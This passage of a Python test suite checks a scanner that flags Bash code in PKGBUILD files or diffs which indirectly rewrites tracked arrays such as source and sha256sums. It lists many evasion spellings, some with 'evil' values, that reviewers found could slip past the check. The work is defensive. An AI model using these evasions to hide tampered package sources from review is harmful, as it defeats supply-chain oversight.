            "declare -n source=other", "declare -n source", "declare -n -- ref=source", 'declare -nr "ref=source"',
            "declare -g -n ref=sha256sums", "f() { local -n ref=source; }", "declare -n a=b ref=source",
        ])

    def test_loop_forms(self) -> None:
        self.assert_fires([
            "for source in a b; do :; done", "for source; do :; done", "select source in a b; do break; done",
            "select source; do break; done", "x; for source in a; do :; done", "do for source in a; do :; done",
        ])

    def test_parameter_expansion_forms(self) -> None:
        self.assert_fires([
            ": ${source[0]:=URL}", ": ${source:=URL}", ": ${source=URL}", ': "${source[1]=URL}"',
            "x=${y:-${source:=z}}", ": ${source[$i]:=URL}", 'echo "${sha256sums:=SKIP}"', "echo $$${source:=x}",
            "echo '\\'${source:=x}", "echo a#b ${source:=x}",
        ])

    def test_command_positions(self) -> None:
        for template in (
            "{}", "echo hi; {}", "echo hi && {}", "echo hi || {}", "echo hi | {}", "echo hi & {}", "if x; then {}; fi",
            "if {}; then :; fi", "if x; then :; else {}; fi", "while {}; do :; done", "until {}; do :; done",
            "for x in y; do {}; done", "{{ {}; }}", "f() {{ {}; }}", "f()  {{ {}; }} ; f", "function f {{ {}; }}",
            "(  {} )", "case x in x) {} ;; esac", "time {}", "time -p -- {}", "! {}", "FOO=1 {}", "FOO=1 BAR=2 {}",
            "x=(a b) {}", "x[0]=1 {}", "{} # comment", "{} > out", "2>&1 {}", ">out {}", "x=1; y=2 {}",
            "echo \"$(true)\"; {}", "declare -a x=(a b); {}",
        ):
            for body in ("read -a source", "printf -v source %s x", "mapfile -t source", "declare -n r=source",
                         "for source in a; do :; done"):
                with self.subTest(template=template, body=body):
                    self.assertTrue(self.fired(template.format(body)))

    def test_builtin_and_command_before_the_command(self) -> None:
        for template in (
            "builtin {}", "command {}", "command -p -- {}", "builtin command builtin {}", "'builtin' {}",
            "{{builtin,command}} {}", "$'builtin' {}", "time builtin {}", "FOO=1 builtin {}", "echo; command -p {}",
        ):
            for body in ("read -a source", "printf -v source %s x", "mapfile -t source", "declare -n r=source"):
                with self.subTest(template=template, body=body):
                    self.assertTrue(self.fired(template.format(body)))

    def test_quoting_and_spelling_of_the_name_and_the_command(self) -> None:
        self.assert_fires([
            "read -a 'source'", 'read -a "source"', 'read -a "so"urce', "read -a s'ource'", "read -a so\\urce",
            "read -a $'sour'ce", "read -a $'sour\\x63e'", "read -a $\"source\"", "read -a {source,x}",
            "read -a sour{c,}e", "read -a {sour,x}ce", "printf -v {source,x} %s a", "printf -v 'so'\"urce\" x",
            "mapfile -t $'source'", "mapfile -t {sha256,x}sums", "declare -n r=$'source'", "declare -n r={source,x}",
            "$'r\\x65ad' -a source", '"re"ad -a source', "'read' -a source", "r\\ead -a source", "re{a,}d -a source",
            "{read,x} -a source", "$'read' -a source", "{builtin,command} read -a source",
            "{builtin,command} -- {read,x} -a source", "printf -v source[{0,1}] %s a",
        ])

    def test_names_that_are_only_known_when_the_script_runs(self) -> None:
        self.assert_fires([
            'read -a "${n}rce"', 'read -a "$n"', "read -a $n", "read -a `x`", 'read -a "`x`"', "read -r $var",
            'printf -v "$v" %s x', "printf -v $v %s x", "printf -v 'a'$v x", "printf -v \"${a[0]}\" x",
            'mapfile -t "$n"', "mapfile -t $n < f", "readarray -t ${n[0]}", 'declare -n ref="$1"', "local -n ref=$x",
            'declare -n "$x"=y', "declare -n ref=$((1))", "read -a so*", "read -a ?ource", "read -a so[u]rce",
            "mapfile -t so*", "printf -v s?urce x", "read -a x$'$'$y", "declare -n ref=so*",
        ])

    def test_evasions_found_by_the_security_review_are_reported(self) -> None:
        # A NUL is dropped by Bash; a bare name reference can be pointed at a tracked array later; ``{fd}<`` is a
        # redirection; ``sourc[e]`` is a pattern; a variable can name the command.
        self.assert_fires([
            "read -a so\x00urce", "re\x00ad -a source", "declare -n foo", "typeset -n foo", "f() { local -n foo; }",
            "{fd}< /dev/null read -a source", "{fd}<f read -a source", "read -a sourc[e]", "read -a sha256sum[s]",
            "mapfile -t sourc[e] < /dev/null", "printf -v sourc[e] %s a", "read -a depends_x86_6[4]",
            "$r -a source", '"$r" -a source', "command $r -a source", "$(echo read) -a source", "${r} source",
        ])
        self.assert_silent([
            "read -r line[0]", "read -r arr[index]", "$r -a line", "$r -r lines", "$CC -o out main.c",
            "{fd}< /dev/null read -r line",
        ])

    def test_a_hash_inside_a_parameter_expansion_is_no_comment(self) -> None:
        self.assert_fires([": ${x:- #} ${source:=y}", ': "${x:- #}" ${source:=y}', ": ${x:-${y:- #}} ${source:=y}"])

    def test_name_references_dynamic_declarations_and_named_commands_are_reported(self) -> None:
        # A reference can be pointed at a tracked array later, by an assignment or by a loop; ``declare -a "$n=(…)"``
        # names its array when the script runs; a variable set to ``read`` names the command.
        self.assert_fires([
            "declare -n ref=other", "declare -n ref=line[0]", "local -n arr=line", "declare -n r=dummy",
            'declare -a "$n=(a b)"', 'declare -a "${n}=(a b)"', 'typeset "$n=x"', 'local "$n"', 'export "$n=x"',
            'readonly "$n=x"', "r=read", "r=mapfile; $r -t x", 'cmd="printf"', "x=1 r='readarray'", "r=read; n=source; $r -a $n",
            "r+=read", "f() { local r=declare; }", "FOO=read -a source",
            "x=1 r=read", "local r=read", "export r=builtin",
        ])
        self.assert_silent([
            "declare -a x=(a b)", 'local x="$1"', "local x=$y", "export PATH=$PATH:/x", "export x", "readonly x=1",
            'export "x=$y"', "# r=read", "r=reading", "r=readme", "r=local_x", "x=printf_out",
            "declare -x name", "declare +n x",
        ])

    def test_security_review_round_three_cases(self) -> None:
        self.assert_fires([
            # A ``}`` inside double quotes, or inside ``$(…)`` or a backquote, does not end the ``${``.
            """echo ${a:-"}'"${source=1}''}""", """echo "${a:-"}"}'${source=1}'\"""", "echo ${a:-$(echo }) # ${source=1}}",
            "echo ${a:-$((1 + (2))) # ${source=1}}", "echo ${a:-`echo }` # ${source=1}}",
            # An option only the running script knows, or ``+x`` before ``-n``.
            "declare -$x r=source", "declare +x -n r=source", "typeset +x -n r", "printf -$x source %s val",
            "printf -${x} source %s val", "printf $o source %s val", 'declare "-$x" r=source',
            # A command name spelled with quotes, an escape or ``$'…'``.
            'r=re""ad', "r=\\read", "r=$'read'", "r='re'ad", 'r="mapfile"', "r=\\builtin; $r read -a $n",
        ])
        self.assert_silent([
            'printf "%s\\n" "$x"', "printf '%s\\n' source", 'printf -v line "$x"', "r=re", "r=reading", "r=$'rea'",
            "declare +x y", "declare +n source", "echo r=read", "make SHELL=command", 'echo "use mode=read"',
            'source=("a::https://e.org/x?a=1&op=read")', 'local source_dir="$srcdir"', "local -r source_dir=$1",
            "export source_url=$x", "readonly depends_file=$x", 'printf \'%s\\n\' "$x" source', "local mode=$x depends",
        ])

    def test_a_parameter_assignment_is_found_as_text_wherever_it_stands(self) -> None:
        # No quote, comment or nesting is read, so none can hide it: a comment or single quotes only add findings.
        self.assert_fires([
            "echo '${source:=x}'", "echo \\${source:=x}", 'echo "\\${source:=x}"', "echo $'${source:=x}'",
            "echo a # ${source:=x}", "echo a # b ${source:=x}", "echo $${source:=x}", ": $(:)#${source=1}",
            ": `echo #`${source=1}`", ': "$(: \'"\')${source=1}\'"', ": $(('${source=1}'))",
            ': ${x:-$(echo ")" } ) # ${source=1}}', ": ${x:-$(case 1 in 1) echo }; esac) # ${source=1}}",
            "echo ${a:-$(echo })} # ${source=1}", "echo a # ${source:=y}", ": ${x:-a} # ${source:=y}",
        ])

    def test_dynamic_options_only_count_in_option_position(self) -> None:
        self.assert_fires([
            "declare -$x r", 'x=n; v=source; declare -$x r=$v', "o=-v n=source; printf $o $n %s v", 'printf "$o" "$n" %s v',
            "typeset -$x r", "local -$x r", "declare -r -$x r",
        ])
        self.assert_silent([
            'printf "%s\\n" "$x"', "printf '%s %s\\n' \"$x\" sha256sums", "printf -v line \"$x\"", 'local x="$1"',
            "declare -r x=$y", "export CFLAGS=\"${CFLAGS} -O2\"",
        ])

    def test_security_review_round_five_cases(self) -> None:
        self.assert_fires([
            # A ``]`` inside ``$(…)``, a backquote or ``${…}`` in the subscript ends it in Bash, not in the line.
            ": ${source[$(: ])0]:=evil}", ": ${source[$(: ])0]=evil}", ': "${source[`: ]`0]=evil}"',
            ': "${source[${u:+]}0]:=evil}"', ": ${source[`'`]:=evil}", ": ${source[$(]]0)]:=evil}",
            # An option word the running script spells.
            'read "-$x" <<< evil', "read -$x <<< evil", "mapfile -$x <<< evil", "typeset -$x", "local -$x", "declare -$x",
            # A command name the running script spells, followed by an assignment.
            "c=export; $c source=evil", "r=readonly; $r source=evil", "c=readonly; $c -a source=evil",
            "c=declare; $c source[0]=evil", 'c=export; $c "source=evil"',
        ])
        self.assert_silent([
            "echo ${source[$i]}", "echo ${source[${i}]}", "echo ${source[$((i+1))]}", 'read -p "$prompt" line',
            "read -r -p \"$prompt\" line", "mapfile -t lines < \"$f\"",
        ])

    def test_security_review_round_two_cases(self) -> None:
        self.assert_fires([
            # A brace sequence makes the pattern ``sourc[e]`` after Bash expands the word.
            "read sourc[{a..f..4}]", "read -a sourc[{e,f}]", "read -a sourc[a-f]",
            # Quotes start afresh inside ``${…}``, also inside double quotes, and a ``}`` in quotes does not end it.
            ': "${x:-"\'"}" ${source:=y}', ": ${x:-\"}\" #} ${source:=y}", "echo 'a ${source:=y}",
            # A single quote in ``"${…}"`` is text, so it opens no quote that swallows the rest of the line.
            ': "${x:-\'}" ${source:=y} \'z\'', ': "${x:-${y:-\'}}" ${source:=y} \'z\'',
        ])

    def test_a_name_with_many_characters_in_brackets_stays_linear(self) -> None:
        # Only plain ASCII characters can complete a tracked name: no more than a few dozen are tried.
        chars = "".join(sorted(set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_+")))
        for suffix in ("", "e"):
            line = "read -a " + "n" * 400_000 + "[" + chars * 3 + suffix + "]"
            with self.subTest(suffix=suffix):
                start = time.perf_counter()
                array_assigned_indirectly(line)
                self.assertLess(time.perf_counter() - start, 2.0)
        line = "read -a " + "n" * 200_000 + "[" + "".join(chr(0x4E00 + i) for i in range(50_000)) + "]"
        start = time.perf_counter()
        self.assertTrue(array_assigned_indirectly(line))
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_rescanning_a_word_that_expands_to_many_names_stays_linear(self) -> None:
        line = ("read -a " + "{a,b}" * 8 + " ; ") * 2_000
        start = time.perf_counter()
        self.assertFalse(array_assigned_indirectly(line))
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_known_noise_of_the_suffix_pattern_is_pinned(self) -> None:
        # Any ``_suffix`` matches, as for the array readers.
        self.assert_fires(["read -r source_file", "for source_dir in x; do :; done", "mapfile -t depends_on"])

    def test_commands_that_assign_no_tracked_array_are_silent(self) -> None:
        self.assert_silent([
            "read -r line", "mapfile -t lines < f", "readarray -t files", 'for f in "${source[@]}"; do',
            "printf -v var %s x", "echo \"read -a source\"", "echo read -a source",
            "echo 'read -a source'", "git commit -m 'read -a source'", "# read -a source", "    # read -a source",
            "x=1 # read -a source", "echo hi # for source in", "for f in x; do :; done",
            "read -p \"$prompt\" line", 'read -r -p "Enter $x: " line', 'read -rp "$prompt" line',
            'read -r line < "$file"', 'read -r line <<< "$x"', "read -a lines", "printf '%s\\n' source",
            "printf -v 'line$x' x", "printf -v line\\$x x", "read -r $'line'", "mapfile -t $'lines'", "read -r 'li*ne'",
            "read -r line[0]", "declare -a source=(a b)", "source=(a b)", "declare +n source",
            "export -n source", "export source", "readonly source", "eval foo",
            "cmd -a source", "read x -- y", "while read -r line; do :; done < f", "sources=(a b)", "read -a sources",
            "read -a mysource", "read -a Source", "read -a SOURCE", "declare -a x=(read -a source)",
            "local x=(read -a source)", "x=(read -a source)",
            "echo \"$(read -a source)\"", "echo {1..100000}", "echo {1..100000}; read -r line",
            "echo {a,b}{c,d}", "builtin {a,b}{c,d}{e,f} read -a source", "bui{l,}tin read -a source", "for \"source\" in x; do :; done",
            "for 'source' in x; do :; done", "for so\\urce in x; do :; done", "for {source,x} in a; do :; done",
            "echo for source in x", "echo \"for source in x\"", "echo $'read' -a source",
        ])

    def test_expansions_that_read_or_do_not_assign_are_silent(self) -> None:
        self.assert_silent([
            "echo ${source[@]}", 'echo "${#source[@]}"', "echo ${source:-x}", "echo ${source:+x}", "echo ${source:?x}",
            "echo ${!source}", "echo ${#source}", "echo ${source%x}", "echo ${source#x}", "echo ${source:1:2}",
            "echo ${source/a/b}", "echo ${sources:=x}", "echo ${mysource:=x}", "echo ${line:=x}", "echo $$ {source:=x}", 
            "echo $source=x", "echo $source:=x", ": ${source[@]:?x}", "echo ${x:-$source}",
        ])

    def test_a_comment_hides_the_rest_of_the_line_only(self) -> None:
        self.assert_silent(["read -r line # read -a source", "echo a ;# read -a source", "echo a # b; read -a source"])
        self.assert_fires(["read -a source # comment", "echo a#b; read -a source"])

    def test_padding_with_expansions_hides_nothing(self) -> None:
        padding = "{a,b}" * 20
        self.assert_fires([
            f"echo {padding}; {{builtin,command}} read -a source",
            f"{{builtin,command}} read -a source {padding}",
            f"{{builtin,command}} read -a source {padding} {padding}",
            f"read -r {padding} -a source",
            f"read -a {padding}",
            f"mapfile -t {padding}",
            f"printf -v {padding} x",
            f"builtin {padding} read -a source",
            f"{padding} -a source",
            f"declare -n {padding}=x",
            "read -r {1..100000}",
            "mapfile -t {1..100000}",
            "builtin {1..100000} read -a source",
            "{1..100000} -a source",
            "declare -n {1..100000}=x",
        ])

    def test_diff_added_line_is_reported(self) -> None:
        text = diff("+pkgname=x", "+read -a source < list", new_file=True)

        found = [(f.severity, f.line_number) for f in findings_with(scan_diff_text(text), self.RULE)]

        self.assertEqual(found, [(Severity.MEDIUM, 2)])

    def test_diff_context_and_removed_lines_are_not_reported(self) -> None:
        text = diff(" read -a source", "-for source in a; do :; done", "+echo hi", hunk="@@ -1,2 +1,2 @@")

        self.assertEqual(findings_with(scan_diff_text(text), self.RULE), [])

    def test_a_continued_line_is_read_whole(self) -> None:
        self.assertTrue(findings_with(scan_text("read -a \\\n  source\n"), self.RULE))
        self.assertTrue(findings_with(scan_text("echo hi; \\\nread -a source\n"), self.RULE))

    def test_clean_sample_has_no_such_finding(self) -> None:
        text = (SAMPLES / "clean.PKGBUILD").read_text(encoding="utf-8")

        self.assertEqual(findings_with(scan_text(text), self.RULE), [])

    def test_cost_stays_linear_on_large_lines_and_files(self) -> None:
        cases = {
            "many words": "read -r " + " ".join(f"w{i}" for i in range(20_000)) + " -a source",
            "many commands": "; ".join(f"echo {{a,b}}{i}" for i in range(20_000)) + "; read -a source",
            "many assignments": "x=1 " * 20_000 + "read -a source",
            "many brace words": "read -r " + " ".join(f"{{a,b}}{i}" for i in range(20_000)),
            "many expansions": ": " + " ".join("${a:=b}" for _ in range(20_000)) + " ${source:=x}",
            "many subscripts": " ".join(f"a[{i}]=1" for i in range(20_000)) + " read -a source",
            "many references": "declare -n " + " ".join(f"r{i}=x{i}" for i in range(20_000)) + " r=source",
            "unclosed subscripts": ": " + "${source[" * 20_000 + "=",
            "nested subscripts": "${source[" * 5_000 + "0" + "]}" * 5_000 + " ${source:=x}",
            "unclosed other subscripts": ": " + "${a[" * 20_000 + "= ${source:=x}",
            "many brackets": "read -r a" + "[" * 20_000 + "]*",
        }
        for name, line in cases.items():
            with self.subTest(name=name):
                start = time.perf_counter()
                self.assertTrue(array_assigned_indirectly(line))
                self.assertLess(time.perf_counter() - start, 2.0)
        start = time.perf_counter()
        plain = ["read -r line", "for f in a b; do echo $f; done", "f() { local x=${y:-1}; }"] * 7_000
        self.assertFalse(any(array_assigned_indirectly(line) for line in plain))
        self.assertLess(time.perf_counter() - start, 2.0)
